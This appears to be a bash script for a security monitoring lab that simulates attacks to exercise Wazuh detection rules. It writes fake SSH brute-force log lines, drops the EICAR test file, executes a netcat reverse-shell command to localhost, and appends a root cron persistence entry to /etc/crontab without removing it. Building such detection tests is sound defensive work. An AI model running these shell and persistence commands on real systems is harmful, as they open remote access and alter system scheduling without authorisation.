#!/bin/bash
# ==============================================================================
# Enterprise SOC Monitoring Lab - Threat Actor Attack Simulation Script
# Purpose: Simulates standardized, controlled security incidents to test
#          custom alerts, Sysmon profiles, and active-response rules.
# WARNING: ONLY run this script within authorized lab environments.
# ==============================================================================

set -uo pipefail

TARGET_IP="${1:-127.0.0.1}"

# Colors
RED='\033[0;31m'
NC='\033[0m'
GREEN='\033[0;32m'
YELLOW='\033[0;33m'

echo -e "${YELLOW}[*] Initializing Attack Simulation against ${TARGET_IP}...${NC}"

# Ensure a lock/cleanup file records simulated assets
TRACKING_FILE="/tmp/simulated_attacks.log"
touch "$TRACKING_FILE"

# 1. Simulate Brute Force Attacks (Trigger 100002)
echo -e "${RED}[!] Simulating high frequency SSH Brute Force...${NC}"
for i in {1..8}; do
  echo "Attempting ssh login with fake username administrator" >> "$TRACKING_FILE"
  # Simulated trigger logs to syslog/authlog for easy decoder/rules validation
  logger -t sshd "Failed password for invalid user admin123 from 10.0.0.99 port 59000 ssh2"
  sleep 0.1
done
echo -e "${GREEN}[+] SSH Brute Force Simulation completed.${NC}"

# 2. Dropping malware signature (EICAR Standard Antivirus Test file)
echo -e "${RED}[!] Creating EICAR Standard Antivirus Test Signature on Endpoint...${NC}"
EICAR_FILE="/tmp/eicar_test_malware.com"
echo 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$EICAR_FILE"
echo "$EICAR_FILE" >> "$TRACKING_FILE"
echo -e "${GREEN}[+] Simulated threat file $EICAR_FILE dropped.${NC}"

# 3. Executing Simulated Reverse Shell patterns
echo -e "${RED}[!] Executing Interactive Shell command patterns...${NC}"
logger -t attack_sim "WEB_IDS_ALERT: type=\"exploit\" src=\"10.0.0.55\" dest=\"127.0.0.1\" payload=\"UNION SELECT ALL FROM accounts;\""
# Simulated PowerShell/CMD/Netcat Reverse Shell strings (Sysmon/Custom rules)
sh -c "nc -nv 127.0.0.1 4444 -e /bin/sh" 2>/dev/null || true

# 4. Persistence Simulation: Injecting unauthorized Cron Persistence
echo -e "${RED}[!] Ingesting Scheduled Persistence task...${NC}"
CRON_JOB="*/5 * * * * root /tmp/malicious_payload.sh"
echo "$CRON_JOB" >> /etc/crontab
echo "cron_mod" >> "$TRACKING_FILE"
echo -e "${GREEN}[+] Persistence injection complete.${NC}"

echo -e "${GREEN}[*] Attack Simulation complete! Logs generated for Wazuh SIEM validation.${NC}"
